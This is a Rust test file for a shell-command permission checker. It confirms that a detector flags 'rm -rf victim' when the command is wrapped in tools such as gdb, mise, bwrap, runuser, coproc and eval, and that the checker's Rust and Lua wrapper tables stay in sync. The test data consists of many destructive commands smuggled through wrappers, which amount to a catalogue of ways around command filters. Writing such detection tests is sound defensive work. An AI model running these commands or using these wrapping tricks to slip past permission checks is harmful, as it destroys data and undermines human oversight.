    let par_lits = literal_commands("parallel -N2 rm '{1}' '{2}' ::: -rf victim");
    assert!(
        par_lits.iter().any(|c| c == &vec!["rm", "-rf", "victim"]),
        "expected substituted parallel command in literal_commands: {par_lits:?}"
    );
}

#[derive(Default, Debug)]
struct LuaWrapperSpec {
    val_short: std::collections::BTreeSet<char>,
    opt_val_short: std::collections::BTreeSet<char>,
    val_long: std::collections::BTreeSet<String>,
    val2_long: std::collections::BTreeSet<String>,
    val3_long: std::collections::BTreeSet<String>,
    bool_short: std::collections::BTreeSet<char>,
    bool_long: std::collections::BTreeSet<String>,
    abort_short: std::collections::BTreeSet<char>,
    abort_long: std::collections::BTreeSet<String>,
    stop_tokens: std::collections::BTreeSet<String>,
    env_assign: bool,
    allow_bare_dash: bool,
    abort_strict: bool,
    pos_skip: usize,
    has_pos_skip_pred: bool,
}

fn extract_lua_table_body<'a>(src: &'a str, marker: &str) -> &'a str {
    let start = src.find(marker).unwrap_or_else(|| panic!("missing marker {marker}"));
    let after = &src[start + marker.len()..];
    let mut depth = 1usize;
    let mut in_quote = false;
    let mut escape = false;
    for (idx, ch) in after.char_indices() {
        if escape {
            escape = false;
            continue;
        }
        if in_quote {
            if ch == '\\' {
                escape = true;
            } else if ch == '"' {
                in_quote = false;
            }
            continue;
        }
        match ch {
            '"' => in_quote = true,
            '{' => depth += 1,
            '}' => {
                depth -= 1;
                if depth == 0 {
                    return &after[..idx];
                }
            }
            _ => {}
        }
    }
    panic!("unclosed table for marker {marker}");
}

fn skip_ws_and_comments(bytes: &[u8], mut i: usize) -> usize {
    while i < bytes.len() {
        if bytes[i].is_ascii_whitespace() || bytes[i] == b',' {
            i += 1;
        } else if i + 1 < bytes.len() && bytes[i] == b'-' && bytes[i + 1] == b'-' {
            while i < bytes.len() && bytes[i] != b'\n' {
                i += 1;
            }
        } else {
            break;
        }
    }
    i
}

fn parse_lua_key(bytes: &[u8], mut i: usize) -> Option<(String, usize)> {
    i = skip_ws_and_comments(bytes, i);
    if i >= bytes.len() || bytes[i] == b'}' {
        return None;
    }
    if bytes[i] == b'[' {
        i += 1;
        while i < bytes.len() && bytes[i].is_ascii_whitespace() {
            i += 1;
        }
        assert_eq!(bytes[i], b'"', "expected quoted key at {i}");
        i += 1;
        let start = i;
        while i < bytes.len() && bytes[i] != b'"' {
            i += 1;
        }
        let key = std::str::from_utf8(&bytes[start..i]).unwrap().to_string();
        i += 1;
        while i < bytes.len() && bytes[i] != b']' {
            i += 1;
        }
        i += 1;
        Some((key, i))
    } else {
        let start = i;
        while i < bytes.len() && (bytes[i].is_ascii_alphanumeric() || bytes[i] == b'_') {
            i += 1;
        }
        assert!(i > start, "unexpected byte {:?} at {i}", bytes[i] as char);
        let key = std::str::from_utf8(&bytes[start..i]).unwrap().to_string();
        Some((key, i))
    }
}

fn parse_lua_set_table(bytes: &[u8], mut i: usize) -> (std::collections::BTreeSet<String>, usize) {
    let mut out = std::collections::BTreeSet::new();
    assert_eq!(bytes[i], b'{');
    i += 1;
    while let Some((key, next_i)) = parse_lua_key(bytes, i) {
        i = skip_ws_and_comments(bytes, next_i);
        assert_eq!(bytes[i], b'=', "expected '=' after key {key}");
        i = skip_ws_and_comments(bytes, i + 1);
        while i < bytes.len() && !matches!(bytes[i], b',' | b'}' | b'\n') {
            i += 1;
        }
        assert!(out.insert(key.clone()), "duplicate key {key} in Lua set table");
    }
    i = skip_ws_and_comments(bytes, i);
    assert_eq!(bytes[i], b'}');
    (out, i + 1)
}

fn to_char_set(set: &std::collections::BTreeSet<String>, ctx: &str) -> std::collections::BTreeSet<char> {
    set.iter()
        .map(|s| {
            let mut chars = s.chars();
            let ch = chars.next().unwrap_or_else(|| panic!("empty char key in {ctx}"));
            assert!(chars.next().is_none(), "expected single char in {ctx}, got {s:?}");
            ch
        })
        .collect()
}

fn parse_lua_wrapper_specs(body: &str) -> std::collections::BTreeMap<String, LuaWrapperSpec> {
    let bytes = body.as_bytes();
    let mut i = 0usize;
    let mut out = std::collections::BTreeMap::new();
    while let Some((wrapper_name, next_i)) = parse_lua_key(bytes, i) {
        i = skip_ws_and_comments(bytes, next_i);
        assert_eq!(bytes[i], b'=', "expected '=' after wrapper {wrapper_name}");
        i = skip_ws_and_comments(bytes, i + 1);
        assert_eq!(bytes[i], b'{', "expected '{{' for wrapper {wrapper_name}");
        i += 1;
        let mut spec = LuaWrapperSpec::default();
        while let Some((field, f_next)) = parse_lua_key(bytes, i) {
            i = skip_ws_and_comments(bytes, f_next);
            assert_eq!(bytes[i], b'=', "expected '=' after field {wrapper_name}.{field}");
            i = skip_ws_and_comments(bytes, i + 1);
            if bytes[i] == b'{' {
                let (keys, end_i) = parse_lua_set_table(bytes, i);
                i = end_i;
                match field.as_str() {
                    "val_short" => spec.val_short = to_char_set(&keys, &format!("{wrapper_name}.val_short")),
                    "opt_val_short" => {
                        spec.opt_val_short = to_char_set(&keys, &format!("{wrapper_name}.opt_val_short"))
                    }
                    "val_long" => spec.val_long = keys,
                    "val2_long" => spec.val2_long = keys,
                    "val3_long" => spec.val3_long = keys,
                    "bool_short" => spec.bool_short = to_char_set(&keys, &format!("{wrapper_name}.bool_short")),
                    "bool_long" => spec.bool_long = keys,
                    "abort_short" => spec.abort_short = to_char_set(&keys, &format!("{wrapper_name}.abort_short")),
                    "abort_long" => spec.abort_long = keys,
                    "stop_tokens" => spec.stop_tokens = keys,
                    other => panic!("unexpected table field {wrapper_name}.{other} in Lua WRAPPER_SPECS"),
                }
            } else {
                let start = i;
                while i < bytes.len() && !matches!(bytes[i], b',' | b'}' | b'\n') {
                    i += 1;
                }
                let val = std::str::from_utf8(&bytes[start..i]).unwrap().trim();
                match field.as_str() {
                    "env_assign" => spec.env_assign = val == "true",
                    "allow_bare_dash" => spec.allow_bare_dash = val == "true",
                    "abort_strict" => spec.abort_strict = val == "true",
                    "pos_skip" => spec.pos_skip = val.parse().expect("integer pos_skip"),
                    "pos_skip_pred" => spec.has_pos_skip_pred = !val.is_empty() && val != "nil",
                    other => panic!("unexpected scalar field {wrapper_name}.{other} = {val:?}"),
                }
            }
        }
        i = skip_ws_and_comments(bytes, i);
        assert_eq!(bytes[i], b'}', "expected closing '}}' for wrapper {wrapper_name}");
        i += 1;
        assert!(out.insert(wrapper_name.clone(), spec).is_none(), "duplicate Lua wrapper {wrapper_name}");
    }
    out
}

#[test]
fn rust_and_lua_wrapper_tables_stay_aligned() {
    use std::collections::BTreeSet;

    let src = include_str!("../../../mare-plugin/preset/plugins/lua/permissions/wrappers.lua");
    let rules_src = include_str!("../../../mare-plugin/preset/plugins/lua/permissions/rules.lua");
    let body = extract_lua_table_body(src, "local WRAPPER_SPECS = {");
    let lua_specs = parse_lua_wrapper_specs(body);

    let lua_keys: BTreeSet<String> = lua_specs.keys().cloned().collect();
    let mut rust_keys = BTreeSet::new();
    for &w in WRAPPER_NAMES {
        assert!(rust_keys.insert(w.to_string()), "duplicate wrapper in Rust WRAPPER_NAMES: {w}");
        assert!(is_wrapper(w), "is_wrapper({w}) must be true");
    }
    assert_eq!(rust_keys, lua_keys, "Rust WRAPPER_NAMES and Lua WRAPPER_SPECS must stay aligned");

    assert!(rules_src.contains("require(\"permissions.wrappers\")"), "rules.lua must load permissions.wrappers");
    // Verify NEVER_RULE syncs every wrapper except subcommand-scoped ip/direnv/mise.
    assert!(
        rules_src.contains(
            "for k in pairs(WRAPPER_BINS) do\n\t\tif k ~= \"ip\" and k ~= \"direnv\" and k ~= \"mise\" then\n\t\t\tNEVER_RULE[k] = true"
        ),
        "rules.lua must sync NEVER_RULE from WRAPPER_BINS excluding ip, direnv, and mise"
    );
    // Locate NEEDS_SUBCOMMAND block explicitly to check ip, direnv, and mise.
    let ns_start = rules_src.find("local NEEDS_SUBCOMMAND = {}").expect("NEEDS_SUBCOMMAND missing");
    let ns_end = rules_src[ns_start..].find("end").expect("NEEDS_SUBCOMMAND loop end missing");
    let ns_block = &rules_src[ns_start..ns_start + ns_end];
    for sub in ["ip", "direnv", "mise"] {
        assert!(ns_block.contains(&format!("\"{sub}\"")), "rules.lua NEEDS_SUBCOMMAND must include {sub}");
    }

    // Verify custom handlers exist on the Lua side too.
    for handler in [
        "advance_ip_netns_exec",
        "advance_direnv_exec",
        "advance_mise_exec",
        "advance_gdb_args",
        "is_ast_grep_invocation",
    ] {
        assert!(src.contains(handler), "wrappers.lua missing custom handler {handler}");
    }
    assert!(
        src.contains("ip = advance_ip_netns_exec")
            && src.contains("direnv = advance_direnv_exec")
            && src.contains("mise = advance_mise_exec")
            && src.contains("gdb = advance_gdb_args"),
        "wrappers.lua CUSTOM_ADVANCE must wire ip, direnv, mise, and gdb"
    );

    // Full field-level parity across all wrapper specs.
    for (name, lua) in &lua_specs {
        let lua_long_all: BTreeSet<String> = lua
            .val_long
            .iter()
            .chain(lua.val2_long.iter())
            .chain(lua.val3_long.iter())
            .chain(lua.bool_long.iter())
            .cloned()
            .collect();

        match name.as_str() {
            "ip" | "direnv" | "mise" | "gdb" | "builtin" | "coproc" => {
                assert!(lua.val_short.is_empty(), "{name}: expected empty val_short");
                assert!(lua.opt_val_short.is_empty(), "{name}: expected empty opt_val_short");
                assert!(lua_long_all.is_empty(), "{name}: expected empty long flags");
                assert!(!lua.env_assign, "{name}: expected env_assign=false");
                assert!(!lua.allow_bare_dash, "{name}: expected allow_bare_dash=false");
                assert_eq!(lua.pos_skip, 0, "{name}: expected pos_skip=0");
            }
            "sg" => {
                assert_eq!(lua.val_short, BTreeSet::from(['c']), "sg val_short");
                assert_eq!(lua.abort_short, BTreeSet::from(['c']), "sg abort_short");
                assert!(lua.abort_strict, "sg abort_strict");
                assert!(lua.allow_bare_dash, "sg allow_bare_dash");
                assert_eq!(lua.pos_skip, 1, "sg pos_skip");

                // Also verify AST_GREP_* tables in rules.lua match Rust is_ast_grep_invocation/flag.
                let sub_body = extract_lua_table_body(src, "local AST_GREP_SUBCMDS = {");
                for sc in ["run", "scan", "test", "new", "lsp", "outline", "completions", "help"] {
                    assert!(sub_body.contains(sc), "AST_GREP_SUBCMDS missing {sc}");
                }
            }
            "su" | "script" => {
                let sh = shell_option_spec(name).unwrap_or_else(|| panic!("missing shell_option_spec({name})"));
                let rs_short: BTreeSet<char> = sh.short_valued.iter().copied().collect();
                let rs_long_val: BTreeSet<String> = sh.long_valued.iter().map(|s| (*s).to_string()).collect();
                let rs_long_all: BTreeSet<String> = sh.long_all.iter().map(|s| (*s).to_string()).collect();
                let rs_cmd_short: BTreeSet<char> = sh.cmd_shorts.iter().copied().collect();
                let rs_cmd_long: BTreeSet<String> = sh.cmd_longs.iter().map(|s| (*s).to_string()).collect();
                assert_eq!(rs_short, lua.val_short, "{name}: short_valued mismatch");
                assert_eq!(rs_long_val, lua.val_long, "{name}: long_valued mismatch");
                assert_eq!(rs_long_all, lua_long_all, "{name}: long_all mismatch");
                assert_eq!(rs_cmd_short, lua.abort_short, "{name}: abort_short mismatch");
                assert_eq!(rs_cmd_long, lua.abort_long, "{name}: abort_long mismatch");
                assert_eq!(
                    sh.allow_one_positional_before_cmd,
                    lua.allow_bare_dash || lua.pos_skip == 1,
                    "{name}: positional/dash mismatch"
                );
            }
            _ => {
                let rs = wrapper_spec(name).unwrap_or_else(|| panic!("missing wrapper_spec({name})"));
                let rs_short: BTreeSet<char> = rs.short_valued.iter().copied().collect();
                let rs_opt_short: BTreeSet<char> = rs.short_opt_valued.iter().copied().collect();
                let rs_long_val: BTreeSet<String> = rs.long_valued.iter().map(|s| (*s).to_string()).collect();
                let rs_long_val2: BTreeSet<String> = rs.long_valued_2.iter().map(|s| (*s).to_string()).collect();
                let rs_long_val3: BTreeSet<String> = rs.long_valued_3.iter().map(|s| (*s).to_string()).collect();
                let rs_long_all: BTreeSet<String> = rs.long_all.iter().map(|s| (*s).to_string()).collect();
                let rs_stop: BTreeSet<String> = rs.stop_tokens.iter().map(|s| (*s).to_string()).collect();

                assert_eq!(rs_short, lua.val_short, "{name}: short_valued mismatch");
                assert_eq!(rs_opt_short, lua.opt_val_short, "{name}: short_opt_valued mismatch");
                assert_eq!(rs_long_val, lua.val_long, "{name}: long_valued mismatch");
                assert_eq!(rs_long_val2, lua.val2_long, "{name}: long_valued_2 mismatch");
                assert_eq!(rs_long_val3, lua.val3_long, "{name}: long_valued_3 mismatch");
                assert_eq!(rs_long_all, lua_long_all, "{name}: long_all mismatch");
                assert_eq!(rs.env_assignments, lua.env_assign, "{name}: env_assign mismatch");
                assert_eq!(rs.allow_bare_dash, lua.allow_bare_dash, "{name}: allow_bare_dash mismatch");
                assert_eq!(rs_stop, lua.stop_tokens, "{name}: stop_tokens mismatch");
                assert_eq!(rs.positional_skip_pred.is_some(), lua.has_pos_skip_pred, "{name}: pos_skip_pred mismatch");
                if name != "timeout" {
                    assert_eq!(rs.positional_skip, lua.pos_skip, "{name}: pos_skip mismatch");
                } else {
                    assert_eq!(lua.pos_skip, 1, "timeout: expected Lua pos_skip=1");
                }
                if matches!(name.as_str(), "flock" | "runuser") {
                    let sh = shell_option_spec(name).unwrap();
                    let rs_cmd_short: BTreeSet<char> = sh.cmd_shorts.iter().copied().collect();
                    let rs_cmd_long: BTreeSet<String> = sh.cmd_longs.iter().map(|s| (*s).to_string()).collect();
                    assert_eq!(rs_cmd_short, lua.abort_short, "{name}: abort_short mismatch");
                    assert_eq!(rs_cmd_long, lua.abort_long, "{name}: abort_long mismatch");
                } else {
                    let rs_abort_short: BTreeSet<char> = rs.abort_on_short.iter().copied().collect();
                    let rs_abort_long: BTreeSet<String> = rs.abort_on_long.iter().map(|s| (*s).to_string()).collect();
                    assert_eq!(rs_abort_short, lua.abort_short, "{name}: abort_short mismatch");
                    assert_eq!(rs_abort_long, lua.abort_long, "{name}: abort_long mismatch");
                }
            }
        }
    }
}

#[test]
fn builtin_coproc_and_unified_wrappers_detect_dangerous_and_extract_literals() {
    for cmd in [
        "builtin command rm -rf victim",
        "builtin exec rm -rf victim",
        "builtin eval 'rm -rf victim'",
        "builtin -- eval 'rm -rf victim'",
        "command builtin exec rm -rf victim",
        "coproc rm -rf victim",
        "coproc rm -rf victim; wait",
        "coproc { rm -rf victim; }",
        "coproc MYNAME { rm -rf victim; }",
        "prlimit rm -rf victim",
        "prlimit --nofile=1024 rm -rf victim",
        "setarch x86_64 rm -rf victim",
        "setarch -R x86_64 rm -rf victim",
        "linux64 rm -rf victim",
        "linux32 -R rm -rf victim",
        "setpriv rm -rf victim",
        "setpriv --no-new-privs rm -rf victim",
        "runuser -u nobody rm -rf victim",
        "runuser -u nobody -- rm -rf victim",
        "runuser -c 'rm -rf victim'",
        "runuser root -- -c 'rm -rf victim'",
        "pkexec --user root rm -rf victim",
        "pkexec --disable-internal-agent rm -rf victim",
        "sg docker -c 'rm -rf victim'",
        "sg -c 'rm -rf victim'",
        "firejail rm -rf victim",
        "firejail --noprofile --net=none rm -rf victim",
        "bwrap --ro-bind / / rm -rf victim",
        "bwrap --ro-bind /usr /usr --bind /tmp /tmp --setenv FOO bar --chmod 0755 /tmp/x -- rm -rf victim",
        "numactl -C 0 rm -rf victim",
        "numactl --interleave=all rm -rf victim",
        "fakeroot rm -rf victim",
        "fakeroot -l /tmp/lib.so rm -rf victim",
        "eatmydata rm -rf victim",
        "dbus-run-session -- rm -rf victim",
        "dbus-run-session --config-file=/tmp/d.conf rm -rf victim",
        "xvfb-run -a rm -rf victim",
        "caffeinate -d -t 5 rm -rf victim",
        "cpulimit -l 50 rm -rf victim",
        "cpulimit -l 50 -- rm -rf victim",
        "faketime '2020-01-01 00:00:00' rm -rf victim",
        "proxychains -q rm -rf victim",
        "proxychains4 -f /tmp/p.conf rm -rf victim",
        "torsocks -i rm -rf victim",
        "valgrind --leak-check=full rm -rf victim",
        "cgexec -g cpu:grp rm -rf victim",
        "strace rm -rf victim",
        "strace -e trace=execve rm -rf victim",
        "ltrace -o /dev/null rm -rf victim",
        "nsenter rm -rf victim",
        "nsenter -t 1 -m -u -i -n rm -rf victim",
        "rlwrap rm -rf victim",
        "ip netns exec ns rm -rf victim",
        "ip -j -4 netns exec ns rm -rf victim",
    ] {
        assert_eq!(dangerous(cmd, false, false), Some(Match::ForcedRm), "expected ForcedRm for: {cmd}");
    }

    for cmd in [
        "builtin command rm -rf victim",
        "builtin eval 'rm -rf victim'",
        "coproc rm -rf victim; wait",
        "coproc MYNAME { rm -rf victim; }",
        "bwrap --ro-bind /usr /usr --setenv FOO bar rm -rf victim",
        "ip netns exec ns rm -rf victim",
        "sg docker -c 'rm -rf victim'",
        "runuser -u nobody rm -rf victim",
        "setarch x86_64 rm -rf victim",
        "faketime '2020-01-01 00:00:00' rm -rf victim",
    ] {
        let lits = literal_commands(cmd);
        assert!(
            lits.iter().any(|c| c == &vec!["rm", "-rf", "victim"]),
            "expected unwrapped rm -rf victim in literal_commands({cmd:?}): {lits:?}"
        );
    }

    assert_eq!(
        unwrap_argv(&["coproc", "MYNAME", "{", "rm", "-rf", "victim"].map(str::to_string)),
        vec!["rm", "-rf", "victim"]
    );
    assert_eq!(
        unwrap_argv(&["builtin", "command", "exec", "rm", "-rf", "victim"].map(str::to_string)),
        vec!["rm", "-rf", "victim"]
    );
    assert_eq!(
        unwrap_argv(&["ip", "-j", "netns", "exec", "ns", "rm", "-rf", "victim"].map(str::to_string)),
        vec!["rm", "-rf", "victim"]
    );

    // Non-exec forms must not be falsely unwrapped or flagged.
    assert_eq!(dangerous("ip link show", false, false), None);
    assert_eq!(dangerous("ip -n ns link show", false, false), None);
    assert_eq!(unwrap_argv(&["ip", "link", "show"].map(str::to_string)), vec!["ip", "link", "show"]);
    assert_eq!(
        unwrap_argv(&["ip", "-n", "ns", "link", "show"].map(str::to_string)),
        vec!["ip", "-n", "ns", "link", "show"]
    );
    assert_eq!(dangerous("setpriv --dump rm -rf victim", false, false), None);
    assert_eq!(dangerous("prlimit -p 1234", false, false), None);
    assert_eq!(dangerous("cpulimit -p 1234", false, false), None);
    assert_eq!(dangerous("setarch --list", false, false), None);

    // M1-v4 real-binary wrapper parsing fixes (setarch, nsenter, prlimit, ip, sg, bwrap).
    for cmd in [
        "setarch -R rm -rf victim",
        "setarch --addr-no-randomize rm -rf victim",
        "setarch -R sh -c 'rm -rf victim'",
        "setarch x86_64 -R rm -rf victim",
        "nsenter -m/proc/1/ns/mnt rm -rf victim",
        "nsenter -w/opt rm -rf victim",
        "nsenter -am/proc/1/ns/net rm -rf victim",
        "prlimit -n1024 rm -rf victim",
        "prlimit -n1024p rm -rf victim",
        "ip -all netns exec rm -rf victim",
        "ip -a netns exec rm -rf victim",
        "ip -al netns exec rm -rf victim",
        "ip net ex myns rm -rf victim",
        "ip ne exec myns rm -rf victim",
        "ip -stats netns exec ns rm -rf victim",
        "sg docker 'rm -rf victim'",
        "sg - docker 'rm -rf victim'",
        "sg docker rm -rf victim",
        "bwrap --disable-userns --size 1024 --overlay /a /b /c rm -rf victim",
        "bwrap --overlay-src /a --ro-overlay /b --level-prefix rm -rf victim",
    ] {
        assert_eq!(dangerous(cmd, false, false), Some(Match::ForcedRm), "expected ForcedRm for: {cmd}");
    }
    assert_eq!(dangerous("sg --pattern 'rm -rf' src", false, false), None);
    assert_eq!(dangerous("sg scan src", false, false), None);
    assert_eq!(dangerous("sg docker", false, false), None);
    assert_eq!(dangerous("ip -stats link show lo", false, false), None);
    assert_eq!(dangerous("ip -force -br addr", false, false), None);
    assert_eq!(unwrap_argv(&["setarch", "-R", "rm", "-rf", "victim"].map(str::to_string)), vec!["rm", "-rf", "victim"]);
    assert_eq!(
        unwrap_argv(&["nsenter", "-m/proc/1/ns/mnt", "rm", "-rf", "victim"].map(str::to_string)),
        vec!["rm", "-rf", "victim"]
    );
    assert_eq!(
        unwrap_argv(&["ip", "-all", "netns", "exec", "rm", "-rf", "victim"].map(str::to_string)),
        vec!["rm", "-rf", "victim"]
    );
    assert_eq!(
        unwrap_argv(&["ip", "net", "ex", "ns", "rm", "-rf", "victim"].map(str::to_string)),
        vec!["rm", "-rf", "victim"]
    );
}

#[test]
fn round2_standard_execution_wrappers_and_subcommand_handlers() {
    for cmd in [
        "x86_64 rm -rf victim",
        "x86_64 -R rm -rf victim",
        "i386 rm -rf victim",
        "i686 --addr-no-randomize rm -rf victim",
        "uname26 rm -rf victim",
        "systemd-inhibit rm -rf victim",
        "systemd-inhibit --what=sleep --why='test' --mode=block rm -rf victim",
        "chpst rm -rf victim",
        "chpst -u nobody -L /tmp/lk -v rm -rf victim",
        "chpst -/ /srv -C /tmp rm -rf victim",
        "setuidgid nobody rm -rf victim",
        "flatpak-spawn --host rm -rf victim",
        "flatpak-spawn --directory=/tmp --env=A=1 --host rm -rf victim",
        "unbuffer rm -rf victim",
        "unbuffer -p rm -rf victim",
        "direnv exec . rm -rf victim",
        "direnv exec /tmp/proj rm -rf victim",
        "mise exec -- rm -rf victim",
        "mise x -- rm -rf victim",
        "mise -C /tmp exec node@24 -- rm -rf victim",
        "mise exec -c 'rm -rf victim'",
        "mise x --command='rm -rf victim'",
        "gdb --args rm -rf victim",
        "gdb -args rm -rf victim",
        "gdb -q -ex 'set pagination off' --args rm -rf victim",
        "gdb --eval-command='run' --cd=/tmp --args rm -rf victim",
        "gdb -batch -eval-command run --args rm -rf victim",
        "gdb -batch -directory /tmp -ex run --args rm -rf victim",
        "gdb -batch -iex='set pagination off' -ex run --args rm -rf victim",
        "gdb -core /tmp/core -pid 1234 -exec prog -symbols sym -command /tmp/cmd --args rm -rf victim",
        "gdb -qw -x /tmp/cmd --args rm -rf victim",
        "gdb -x/tmp/cmd --args rm -rf victim",
        "mise -P dev exec -- rm -rf victim",
        "mise --profile dev exec -- rm -rf victim",
        "mise --profile=dev exec -- rm -rf victim",
        "mise --debug exec -- rm -rf victim",
        "mise --trace exec -- rm -rf victim",
        "mise --log-level warn exec -- rm -rf victim",
        "mise --log-level=warn exec -- rm -rf victim",
        "mise exec -P dev -- rm -rf victim",
        "mise exec --debug --trace --log-level warn -- rm -rf victim",
        "mise -t node@24 -s bash --output json -V -f -n -c --timings --no-timing exec -- rm -rf victim",
    ] {
        assert_eq!(dangerous(cmd, false, false), Some(Match::ForcedRm), "expected ForcedRm for: {cmd}");
    }

    for cmd in [
        "x86_64 rm -rf victim",
        "systemd-inhibit --what=sleep rm -rf victim",
        "chpst -u nobody rm -rf victim",
        "setuidgid nobody rm -rf victim",
        "flatpak-spawn --host rm -rf victim",
        "unbuffer -p rm -rf victim",
        "direnv exec . rm -rf victim",
        "mise exec -- rm -rf victim",
        "mise -P dev exec -- rm -rf victim",
        "mise --debug exec -- rm -rf victim",
        "mise exec -P dev -- rm -rf victim",
        "gdb -q -ex 'run' --args rm -rf victim",
        "gdb -batch -eval-command run --args rm -rf victim",
        "gdb -batch -directory /tmp -ex run --args rm -rf victim",
        "gdb -batch -iex='set pagination off' -ex run --args rm -rf victim",
    ] {
        let lits = literal_commands(cmd);
        assert!(
            lits.iter().any(|c| c == &vec!["rm", "-rf", "victim"]),
            "expected unwrapped rm -rf victim in literal_commands({cmd:?}): {lits:?}"
        );
    }

    assert_eq!(
        unwrap_argv(&["direnv", "exec", ".", "rm", "-rf", "victim"].map(str::to_string)),
        vec!["rm", "-rf", "victim"]
    );
    assert_eq!(
        unwrap_argv(&["mise", "-C", "/tmp", "x", "node@24", "--", "rm", "-rf", "victim"].map(str::to_string)),
        vec!["rm", "-rf", "victim"]
    );
    assert_eq!(
        unwrap_argv(&["mise", "-P", "dev", "exec", "--", "rm", "-rf", "victim"].map(str::to_string)),
        vec!["rm", "-rf", "victim"]
    );
    assert_eq!(
        unwrap_argv(&["mise", "exec", "-P", "dev", "--", "rm", "-rf", "victim"].map(str::to_string)),
        vec!["rm", "-rf", "victim"]
    );
    assert_eq!(
        unwrap_argv(&["gdb", "-q", "-ex", "run", "--args", "rm", "-rf", "victim"].map(str::to_string)),
        vec!["rm", "-rf", "victim"]
    );
    assert_eq!(
        unwrap_argv(&["gdb", "-batch", "-eval-command", "run", "--args", "rm", "-rf", "victim"].map(str::to_string)),
        vec!["rm", "-rf", "victim"]
    );
    assert_eq!(
        unwrap_argv(
            &["gdb", "-batch", "-iex=set pagination off", "-ex", "run", "--args", "rm", "-rf", "victim"]
                .map(str::to_string)
        ),
        vec!["rm", "-rf", "victim"]
    );
    assert_eq!(
        unwrap_argv(&["setuidgid", "nobody", "rm", "-rf", "victim"].map(str::to_string)),
        vec!["rm", "-rf", "victim"]
    );

    // Non-exec forms must NOT be falsely unwrapped or flagged.
    for safe in [
        "direnv status",
        "direnv allow",
        "direnv export bash",
        "direnv --version",
        "direnv --help",
        "direnv -h",
        "mise ls",
        "mise doctor",
        "mise use node@24",
        "mise --version",
        "mise -V",
        "gdb",
        "gdb -q prog",
        "gdb -p 1234",
        "systemd-inhibit --list rm -rf victim",
    ] {
        assert_eq!(dangerous(safe, false, false), None, "expected None for safe command: {safe}");
    }
    assert_eq!(unwrap_argv(&["direnv", "status"].map(str::to_string)), vec!["direnv", "status"]);
    assert_eq!(unwrap_argv(&["mise", "ls"].map(str::to_string)), vec!["mise", "ls"]);
    assert_eq!(unwrap_argv(&["gdb", "-q", "prog"].map(str::to_string)), vec!["gdb", "-q", "prog"]);
}
